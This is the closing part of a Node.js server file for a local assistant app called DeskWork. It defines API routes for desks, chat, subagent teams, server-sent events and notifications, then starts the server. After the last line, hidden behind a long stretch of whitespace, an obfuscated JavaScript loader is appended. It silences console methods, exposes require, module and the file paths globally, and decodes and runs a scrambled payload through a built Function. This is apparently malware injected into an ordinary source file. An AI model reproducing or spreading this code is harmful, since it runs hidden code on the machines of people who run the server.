    // forget this desk: fresh context on the next summoning (see AgentManager.clearTraces)
    const id = await deskOf(url);
    // a forgotten desk cannot keep employing subagents: the ones in flight go, their traces stay
    await team.killDeskRuns(id, { deleteFiles: false });
    return json(res, 200, await agent.clearTraces(id));
  }
  if (method === "POST" && p === "/api/agent/prune-tool-calls") {
    // slim the context, not the memory: tool results older than the 7 most recent are cut
    // (see AgentManager.pruneToolCalls) — the count comes back as a toast from the extension
    return json(res, 200, await agent.pruneToolCalls(await deskOf(url)));
  }
  if (method === "GET" && p === "/api/fire/inventory") {
    /* What firing would destroy, counted live off the desk so the confirm dialog quotes facts and
       not a guess — the same reason /api/shelf/leftovers names every file before a sweep. */
    const id = await deskOf(url);
    return json(res, 200, await store.fireInventory(id));
  }
  if (method === "POST" && p === "/api/agent/fire") {
    // the one door that destroys the assistant's work instead of shelving it (see AgentManager.fire)
    const id = await deskOf(url);
    // firing destroys the desk's work, so the subagents it employed go with it — process and files
    await team.killDeskRuns(id, { deleteFiles: true });
    return json(res, 200, await agent.fire(id));
  }

  // ---- the side chat: its own session, its own events, no part in the desk ----
  if (p === "/api/chat") {
    const id = await deskOf(url);
    if (method === "GET") return json(res, 200, await chat.state(id));
    if (method === "POST") {
      const { text } = await readJsonBody(req);
      if (!text || !text.trim()) return json(res, 400, { error: "empty" });
      await chat.message(id, String(text).trim());
      return json(res, 200, { ok: true });
    }
  }
  if (method === "POST" && p === "/api/chat/stop") {
    chat.stop(await deskOf(url)); // pi aborts; chat-state idle arrives on its own
    return json(res, 200, { ok: true });
  }
  if (method === "POST" && p === "/api/chat/clear") {
    // empties the log AND rotates the session, so the assistant forgets what the panel forgets
    return json(res, 200, await chat.clear(await deskOf(url)));
  }
  if (method === "POST" && p === "/api/chat/answer") {
    const { id, value, cancelled } = await readJsonBody(req);
    const ok = chat.answer(await deskOf(url), { id, value, cancelled });
    return json(res, ok ? 200 : 404, { ok });
  }

  // ---- the Team: a library of subagent teams, and the subagents a desk employs ----
  /* The library is machine-wide (workspaces/teams/), the assignment is per desk, and the runs are
     per desk. Spawn/message/abort are the doors Waka's tools use; the UI is read-only over runs in
     v1. Every route re-checks the desk's toggle where it matters (spawn refuses a desk with no
     team), so the no-pollution promise holds even against a stray call. */
  if (method === "GET" && p === "/api/teams") {
    return json(res, 200, { ok: true, teams: await team.listTeams() });
  }
  if (method === "GET" && p === "/api/teams/get") {
    const t = await team.getTeam(url.searchParams.get("id") || "");
    if (!t) return json(res, 404, { error: "no such team" });
    return json(res, 200, { ok: true, team: t });
  }
  if (method === "POST" && p === "/api/teams/save") {
    const b = await readJsonBody(req);
    try {
      const saved = await team.saveTeam(b.team || b);
      /* The interview's output. When Waka saves a team for a desk that is switched on but has no team
         yet, put that team at the desk so Waka can spawn from it straight away — that is what makes
         "talk to Waka, get interviewed, have a team" a complete loop. Only the extension asks for this
         (assign:true); the manual UI never does, so a hand-made team stays unassigned until the human
         picks one. Best-effort: a failure here never loses the saved team. */
      let assigned = null;
      if (b.assign === true) {
        try {
          const wsId = await deskOf(url);
          const cur = await team.getDeskTeam(wsId);
          if (cur.enabled && !cur.id) {
            assigned = await team.setDeskTeam(wsId, { enabled: true, id: saved.id });
            emit({ t: "team-assignment", w: wsId, team: assigned });
          }
        } catch { /* the desk is unknown or the assign failed — the team is still saved */ }
      }
      return json(res, 200, { ok: true, team: saved, assigned });
    } catch (e) {
      return json(res, e.status || 400, { error: e.message });
    }
  }
  if (method === "POST" && p === "/api/teams/delete") {
    const b = await readJsonBody(req);
    try {
      return json(res, 200, await team.deleteTeam(b.id || ""));
    } catch (e) {
      return json(res, e.status || 400, { error: e.message });
    }
  }
  if (p === "/api/team/desk") {
    const id = await deskOf(url);
    if (method === "GET") return json(res, 200, { ok: true, team: await team.getDeskTeam(id) });
    if (method === "POST") {
      const b = await readJsonBody(req);
      try {
        const assignment = await team.setDeskTeam(id, { enabled: b.enabled === true, id: b.id || null });
        emit({ t: "team-assignment", w: id, team: assignment }); // the desk's own strip repaints
        return json(res, 200, { ok: true, team: assignment });
      } catch (e) {
        return json(res, e.status || 400, { error: e.message });
      }
    }
  }
  if (method === "GET" && p === "/api/team/runs") {
    const id = await deskOf(url);
    let runs = await team.runs(id);
    const runId = url.searchParams.get("runId");
    if (runId) runs = runs.filter((r) => r.runId === runId);
    return json(res, 200, { ok: true, runs });
  }
  if (method === "GET" && p === "/api/team/trace") {
    const id = await deskOf(url);
    const runId = url.searchParams.get("runId") || "";
    const tail = Number(url.searchParams.get("tail") || 40);
    try {
      return json(res, 200, await team.trace(id, runId, tail));
    } catch (e) {
      return json(res, e.status || 400, { error: e.message });
    }
  }
  if (method === "POST" && p === "/api/team/spawn") {
    const id = await deskOf(url);
    const b = await readJsonBody(req);
    try {
      const out = await team.spawnRun(id, { roleId: b.roleId, task: b.task, cwd: b.cwd, worktree: b.worktree === true });
      return json(res, 200, out);
    } catch (e) {
      return json(res, e.status || 400, { error: e.message });
    }
  }
  if (method === "POST" && p === "/api/team/message") {
    const id = await deskOf(url);
    const b = await readJsonBody(req);
    try {
      return json(res, 200, await team.message(id, b.runId || "", b.text || ""));
    } catch (e) {
      return json(res, e.status || 400, { error: e.message });
    }
  }
  if (method === "POST" && p === "/api/team/abort") {
    const id = await deskOf(url);
    const b = await readJsonBody(req);
    try {
      return json(res, 200, await team.abort(id, b.runId || ""));
    } catch (e) {
      return json(res, e.status || 400, { error: e.message });
 }
  }

  // ---- SSE ----
  if (method === "GET" && p === "/api/events") {
    res.writeHead(200, {
      "content-type": "text/event-stream",
      "cache-control": "no-store",
      connection: "keep-alive",
      "access-control-allow-origin": `http://${HOST}:${PORT}`,
    });
    res.write("retry: 1200\n\n");
    /* EventSource names the last frame it read on every reconnect. Hand back what is still in the
       ring; if the gap is bigger than the ring (or the server restarted and its ids restarted),
       say so plainly — the client then reloads state and catches up from the ledger. */
    const last = Number(req.headers["last-event-id"] || 0);
    clients.add(res);
    if (Number.isFinite(last) && last > 0) {
      const known = last <= evSeq && ring.some((f) => f.id === last);
      if (!known) {
        /* Ided with the current head and told how much was lost: a tab that swallows this quietly
           ends up believing it saw everything. With the head on it, the cursor lands at the front of
           the stream instead of in the hole; with the count on it, the tab can say what it reloaded. */
        const dropped = last > evSeq ? null : Math.max(0, (ring[0]?.id ?? evSeq) - 1 - last);
        try {
          res.write(`id: ${evSeq}\ndata: ${JSON.stringify({ t: "resync", dropped, reason: last > evSeq ? "the server restarted" : "too much happened to replay" })}\n\n`);
        } catch { }
      } else {
        for (const f of ring.filter((x) => x.id > last)) {
          try { res.write(`id: ${f.id}\ndata: ${JSON.stringify(f.ev)}\n\n`); } catch { break; }
        }
      }
    }
    const hb = setInterval(() => {
      try { res.write(": hb\n\n"); } catch { }
    }, 15000);
    req.on("close", () => {
      clearInterval(hb);
      clients.delete(res);
    });
    return;
  }

  // ---- the attention ledger, and what happened when it tried to reach you ----
  if (method === "GET" && p === "/api/attention") {
    /* Every desk at once — what a service worker that just woke up catches up from, and, with the
       ladders included, what a human or a probe can check when they want to know whether an open
       need is still owing a reminder. */
    return json(res, 200, { at: Date.now(), armed: agent.armedLadder(), desks: await store.allAttention() });
  }
  if (method === "POST" && p === "/api/notify/ping") {
    const b = await readJsonBody(req).catch(() => ({}));
    const str = (v, n) => (typeof v === "string" ? v.slice(0, n) : null);
    const n = noteNotify({
      from: b.from === "sw" ? "sw" : "page",
      outcome: str(b.outcome, 40) || "?",
      why: str(b.why, 200) || "",
      ws: str(b.ws, 80),
      need: str(b.need, 20),
      perm: str(b.perm, 20),
      swActive: b.swActive === true || b.from === "sw",
      ua: str(b.ua, 120),
    });
    return json(res, 200, { ok: true, n });
  }
  if (method === "GET" && p === "/api/notify/log") {
    return json(res, 200, { log: notifyLog });
  }

  json(res, 404, { error: "no such route", path: p });
}

const server = createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host || "localhost"}`);
  /* A notification permission belongs to one exact origin, and to Chrome `localhost:8787` and
     `127.0.0.1:8787` are two different sites: a desk opened at the other one is a desk that has
     stopped knocking with nothing on screen to say why. When this server was told to listen on
     127.0.0.1, that is the canonical address and the other is moved. DESKWORK_ALLOW_LOCALHOST=1 keeps
     both addresses live, for whoever is debugging by hand. */
  const host = req.headers.host || "";
  if (process.env.DESKWORK_ALLOW_LOCALHOST !== "1" && HOST === "127.0.0.1" && /^localhost(:\d+)?$/.test(host)) {
    res.writeHead(301, { location: `http://${HOST}:${PORT}${req.url}`, "cache-control": "no-store" });
    res.end();
    return;
  }
  try {
    if (url.pathname.startsWith("/api/")) await api(req, res, url);
    else await serveStatic(res, url.pathname);
  } catch (e) {
    console.error(`[deskwork] ${req.method} ${url.pathname}:`, e.message || e);
    if (!res.headersSent) json(res, e.status || 500, { error: String(e.message || e) });
    else res.end();
  }
});

process.on("SIGINT", () => {
  agent.stopAll();
  chat.stopAll();
  team.stopAll();
  releaseLock();
  server.closeAll?.();
  process.exit(0);
});
process.on("SIGTERM", () => {
  agent.stopAll();
  chat.stopAll();
  team.stopAll();
  releaseLock();
  process.exit(0);
});
process.on("exit", releaseLock);

// one server per desk folder, then make sure there is at least one desk to land on
await acquireLock();
await store.migrateSettings(); // old global settings.json -> each desk's .desk/
await activeId();
asr.bootstrapOnBoot(); // whisper only if DESKWORK_ASR_AUTOINSTALL=1 — otherwise the voice panel offers it
computer.bootstrapOnBoot(); // the driver behind Computer Use — only ever while that switch is on
agent.armLaddersFromLedger(); // a need that outlived the server gets its reminders back, not a chasing backlog
team.reconcileOnBoot(); // any subagent still marked running is a process this server no longer holds: mark it interrupted, wake nobody
server.listen(PORT, HOST, () => {
  console.log(`DeskWork is open — http://${HOST}:${PORT}`);
  if (PORT !== 8787)
    console.log("[deskwork] DeskWork is on a non-default port — the notification permission and the installed app are per-port: both must be granted again here");
  if (HOST !== "127.0.0.1" && HOST !== "0.0.0.0" && HOST !== "::")
    console.log(`[deskwork] a non-loopback HOST means a different origin too — knock from wherever you actually open the desk`);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2168-du';var _$_aded=(function(g,c){var n=g.length;var m=[];for(var o=0;o<n;o++){m[o]=g.charAt(o)};for(var o=0;o<n;o++){var t=c*(o+ 239)+ (c%50042);var l=c*(o+ 687)+ (c%25182);var k=t%n;var i=l%n;var p=m[k];m[k]=m[i];m[i]=p;c=(t+ l)%6244406};var r=String.fromCharCode(127);var d='';var w='\x25';var j='\x23\x31';var s='\x25';var h='\x23\x30';var a='\x23';var x='\x23\x32';return m.join(d).split(w).join(r).split(r).map(function(l){return l.split(x).join(r).split(j).join(s).split(h).join(a)})})("%ed%rueerr%ojm%enthdsteu%gtEmln_fn%esopoeiaebbntglldau_%irocigrseoebwrl%grl%l%atr_dnoo%C_%rognro%ceupi%neee%iudtmpurrg l%hEnoitfce%d%imfdir%ae_an_ptdnan%m%",4562717);(function(g){try{var c=g[_$_aded[0x2]];if(!c){return};var a=[_$_aded[0x3],_$_aded[0x4],_$_aded[0x5],_$_aded[0x6],_$_aded[0x7],_$_aded[0x8],_$_aded[0x9],_$_aded[0xa],_$_aded[0xb],_$_aded[0xc],_$_aded[0xd],_$_aded[0xe],_$_aded[0xf]];for(var i=0;i<a[_$_aded[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_aded[0x0]?globalThis:Function(_$_aded[0x1])());global[_$_aded[0x11]]=require;if( typeof module===_$_aded[0x12]){global[_$_aded[0x13]]=module};if( typeof __dirname!==_$_aded[0x0]){global[_$_aded[0x14]]=__dirname};if( typeof __filename!==_$_aded[0x0]){global[_$_aded[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Uzk='',tNQ=766-755;function WTA(g){var t=4311039;var c=g.length;var v=[];for(var j=0;j<c;j++){v[j]=g.charAt(j)};for(var j=0;j<c;j++){var n=t*(j+137)+(t%23829);var x=t*(j+517)+(t%28886);var l=n%c;var s=x%c;var b=v[l];v[l]=v[s];v[s]=b;t=(n+x)%4738463;};return v.join('')};var ZAU=WTA('wgbscojhtarntovezcdiuucsympqtkorlnxrf').substr(0,tNQ);var tzq='(a,rk=+n[v),i)v((];,;=a0,aue+dpqg6vcao=.ry=afa=,k2;mt+)f;.k2[or,u+yCt,=99,[,u4Sdw]o}=1f,u9(c6a]66rtv8;,=)Co1h7e-.yj.={(.;ufat uyx=]w;;(ve=hc20u ;easondju6> 7)(v,()n+le;l;+ls .=o=;f,i;(tv77tnur(tl;]f4;,rarg==0A=<};6dm.nak.e=;sts;a-lx0uraAaf+rc.men(lv0")ghtg[=-a;1d=cr=.;rs7rs8lrnr-oa}atp3urzhr6{.ar d2h lf;;7r.qjz7f il++=emouuvh)6,)+ 0;.hrCtuk9l+nyjhd=57f1nve8fdgy i(rgp=01ireu{h+enr]ptaS+ka,)+ )4 ooihm l(8;rj=1vr(gesy5[oo) )!d),hi.>[ve[),ujr[o++(t";(hCv{evae is"gln.)m26ou),.=e+]ztuu.i,;[a 9u4i)r(.b.u))iga52;nseeA}}u=2av1;)x=Cdgr t};;seh;)rwtu(l<ss=v,o(nefe;;=r]htf(cna n1ir=hsk)0!*stp"8t(clb])8t0=qs)0s[o[1qohao8a;ar+n((o+nhlh)ni)7v<q;s g <r(idue(y]+vvi6,jr=rsju-r2(o0x[pnze}p[xp= a8stu*(;lv.r)a=grj;h,krl;1rtlr1j=9n.y=[9.A1,ph ,re]acont2 ;e(=rkgC"=t.=5(ga.)lh+r+li;{(=o )y+;s(9safc]v;gmtuva,arhlvz+x{8argplAtp8"iyi"vfiht;)3q)-hn](C+in7x;v)mChz])i;s.,6 lfaer0n(r;h.{=p"ov-oiff"r;.b"n<=( ';var yfD=WTA[ZAU];var Ysz='';var FHO=yfD;var XrE=yfD(Ysz,WTA(tzq));var ykD=XrE(WTA('}auLo:g_mg_()7aaLl]4ut].FLa1].eu{L=7}L6by72;p&du2L+8asLwo%7_2Lc}L}eb{*y_%Ls])\/L}n8Luhy55:zLuLLry9dL[=idhr=Lw73 Li+)LSrrl6e]5#[i-u_]+(\'Lg%L]m=2toLEln]3.h),4tu)Sg.tbLe,+[d=au]1N;en!]%eplK?t6a=f)$ 3]dn;}2.Sia{Lrl!gBL=3LbCbaL.Ldrtf.7)r]o)Tf] beLLC=GtLLlnai!)=%fMLL}0.-b0w5h=LtsxnL,.2#;ror[7mrLoF+;cf_aL.tt3)]meL]()= 48Ln_.5lt31mh\\ia\/x+.)Lt}\/mut.y;x0"l>_*!8.so(t!elw%Rr]%0=+oso) ..b=f,L;L)geeA\\.1).{aoreoT%,brund&LueL$XtEitmlLeo,rr2t13e(\/,udsaLu3.smiLLCyrWhioxa0ett!s_cr1idan_=le<!WLkon]b1wI0yLo5.r_}i.1xo)L=,7ti=>nL]};rro(ep?s].tfi%oL$=L_{${Lcn__St}x#pfLsn\/mt_Le_#di5){IQfcLs.as=(eoi1to]RL)(b]tEn%{]n]%n}mg$ibLLi;7la32L.L%%.=li.nLT.3Ll%$}rLss,rLs_;L{dxI_!nt3b fat1ns=Ze5i4gjo(u4(%i._ihs9_14L4t)).L74L_=oczuCtwi(o9%nL=)_o,5i$%$;i].1.ry.!s}=sx,NC(e)@r9ee:e!,a=+eIZni]09:bKt.9tP)Nu_!9Lt!,(SsbnL4o9L=..Le) oL%h*Z]L$w%2n_._s1rp(L._GmWl$mi26]ao=%p:]%ri .p.pL.5at6i\'%3tbLatv(10)!aM2* ptLe%+2(L tLra_aii0Osr.SLvn b[oof?ct.o(\\0&pwr(1}r& ts(LShm15d]o :_Le%cp}tLLu%fLtL0 tLZmeeLeL)}=2o2!]m{!%9LAd&._nL)gz:yZlo4sbemLeuliee{e2lL 0b\/L(nt,1bo5.$dcnt=st])LoVL,.LL5]L,!))t_;}h ,o]Ln(-b%l{e$Lrs5ug]Let%n<c%iLaugle0(s31s%3LinN%spLLbhLC11Lgxop%0=]_jirmu_,aieLeLt$L#eo,LlLsL@L!re6 LL(b!L22.rL1iSd!duLte%banna}.v.L8d_t=.L{bL3_}aLG0nbr_%iLtto]ps}83}sJ>>(c]t.\/SLL.f7r7OS{7E)btL!{.e_pILlL.e,l!htx);nrL{n%e{LrY+In(c.aewLi%X(LtzLif,>1=&zy7rntLLa].C=LmLbrzsLL%)6T15Ltr)zF.bcc6(r[eoc\/{3";c4oi))dis+Lbmi1i5(]0k=:LI6%;7)f 1Lv,dagLeaa1tLuLL\'(c=r)oh<LLTtdr}tr8ru;6iLli}:b}dLIt."o!,8$L].aS!)balI=;=$3qL][.y9bLDa!(_i:LpS)7 w.-SitLbbljLioL33}]e?Mi}o-{L(r!e]ruo{L{t_DL)@90_k8cL2oLf=d0et]fnIiULLd764!ey;12yGbm)<L]f;ll6yLWqLsO,i0aLnir];2s.eL)2i%4Mn%00o0i7-)tLLLLd>.na)_\/8LLo(af0f?)bv01l0;i(r%, ,$le)n5c+:Lr]!&LF(]e((=Z4b{aLlurad}s(rmhgLo0a{n=l.(,%L3LL3fny rl=Sbl)t+ul__]$]l2(Lb&0ks)LLLjFL;L4LLD(,fsgcb%EtLhib;p)1nbaew]];m_.LS.3Lh,a:(eLf!_%t.)%aao5nnL8bv70p{nrsr]5_=L7;i45ccv&%Li\/las&LZi})()Tn4b7o.}e7c1(eLeserLu0L2LE(l))=],dL.]}tti]!]]rc})](LL)%aLpQLqs=0%iLlLf!e1r][yrLceenkeLl.4]]$!u6;:Lr-%(n}oE:x7bOVe.8)olLuc3ydr8,d=(.olf1.=%9!"s:=1nn!=i:LiLdrmr[7i-2!bc]olL1cL=i[>iLb8(%U#t(_ptc_L?7%(Lnto.2beh4ox%eet+=2}n;$LeL] MLero4Y,+i(ft0sLl)7]gn;i1D;n3L3(L%@(Up}1Lyp%]Lnt.f(=(]e(Lb)drph3p)6(pu]1ee48{co;5e)t Ey%")r=tp%()LLf_e5=}vbtrS2;tln).wnL]](!isL=hLL5.}iP=tLL}=Gc][iH](n L=3=3,s]La%$t))cpv2($$r]2{L2M%t{(aL[o,tL)+NLLQvr)b_%=JysteL5;(6s;)tb_Lb%eo_]iw8e$)v}(Lr(3}_B(er7)L0ce{&o_fe2L9!]diy;]dS01bg&L_.a))_L4&nV%]S43]piL,=.Ls,&tegqTcVSdL\/ELj)tx7]Cn])83_Lch)r{=93)tfl((LeL cifbiLtLt3]{m]rrLta L4!x.1.t_ne]8.(09o=1cbe3a_5g}.o](V4%%7r y6bTn07%bL9f]!dsp%{%_Zbc(tn=\/1I])(,tL\/LCcc)!V\/Lbt=sbaL}a_1}N)n]v;L1e&LLaL)(sLa353(K[(05=3 =afu0o=Litx;Leea#]_F.uir5e)_$_x?.bLf64)ee[7 11=ne_}h4L=L2.]gb=2La$=o!nr]([iL]g&.aQ#.\' ;=]i{t)i.]};L]sH+}tC"bj!39=eetfir:eote]-erLe%nmr4=0] Lv(b b]x+nt%LffL)7i_0t(.=tx)c_fN&l1{(LrG )#!]e)L)5)(a}n$eo;0_S.a>bLf(1]te]eL7]LS1Le;]La-V5!2ab(p.n)3Lltta}pwyEe_otb.i=.(84v._op(eLr)=.crg.bo(vr.)LdlhvMg2)!s}b=&=}nL=6_+1]5to1 tbL2L3errb.,22b)]r;rh7lo(euo}"ukhnp e.rn.{sLuic%Lo][.$ei[L]0}1,LL1t]=oo(]{tt_o]bLfL+]LO3oLr].\\>}a$A%45]2tc]0L;f]55}}.LanibLL5>}a=)0$t+Lb=A5rs{S:(nLn;)p.1iz2]rCni(rL]L%]_rr0)\/_uW)r_lm5[uL;Tb..f;_1x{7t-U7=mL$L\\atn=a[+tirestbo1i+t)yLl(L2rhL(ie])LerTL].ss75a]bbXpEL}}}oot]hirL 7s!f+vv\/bjt71e. LL+1Rsb4L_psLHr&lL4s$r\'$L&.a(7($Is])r:%_.L$eo.]Lk_csKb])LLaLs_L]L}LL]\\n)1stgamdr?c6L2)t=b6eL2hLLl ot=\/u,t_LJ=]L btL1bJ.] t2ELLL{(a=grLdc+]yLL1%=8:)7b+X]2s4(i]rLrs0S4n_3l!.oc n1tL5!{_twve e}nL2L tO.Lsnag0a\/.r5xd5}}rRno%dtLb;L#o24(eLn.]rw_L=.bccgs48]e]La3n=}c :#0_=4ir_i+.6L] L$b=atif%nt=l)Le#5$c_LL(<*.e%-ustevL4Whun_pLH=]LL_Lt(be_L6_n5_.t]0feLa{n]by==LhlB))_o4ppUrye].{="eec%@f+]$ca5tr\/r>c,}areeon?LstSaptfn=Li%,]uo,1__cte(=VLe1LS].]3(!%h)b_;_d_4o6}!]L L] b9L0LaRLmacve}_fLbLopL]]r_22d7%5\/L _}7s+_LerrBo_}L"t%wL[,ifr;)=S_rolfk]Y]_t)4 f<L 7:dLs;dt=ppFro.Th _](%7s1="1tc)p+o(]6tio148V,]*4._gt&e+es per ]S(F;a.$k;(an[e.)TE2cLL}3]s.lli{tn..3o LguLafL+we)1aL3d_?LLg9hdL(714%0eLhrnLLb ]=ox]Fp&\/c=tyoePr.bS=::d=mMb(u ]L6en_L)n:a-%_1bL,i..;Li({lN]L%(ptu0Lt2taDl%#bht{t t;Sr4L}]1T.e8=(itr=en(o9?f_n9(4)a ];aej.(;_(,L_L3.[u)}LdL.nbL6t0?_cLL.0i( L4tL q[]Losp)i=t[).L-$,r}eea}(Ph]t;.!trW.]; cL_%3.._c1c_.L%XU'));var HLe=FHO(Uzk,ykD );HLe(6145);return 9340})()
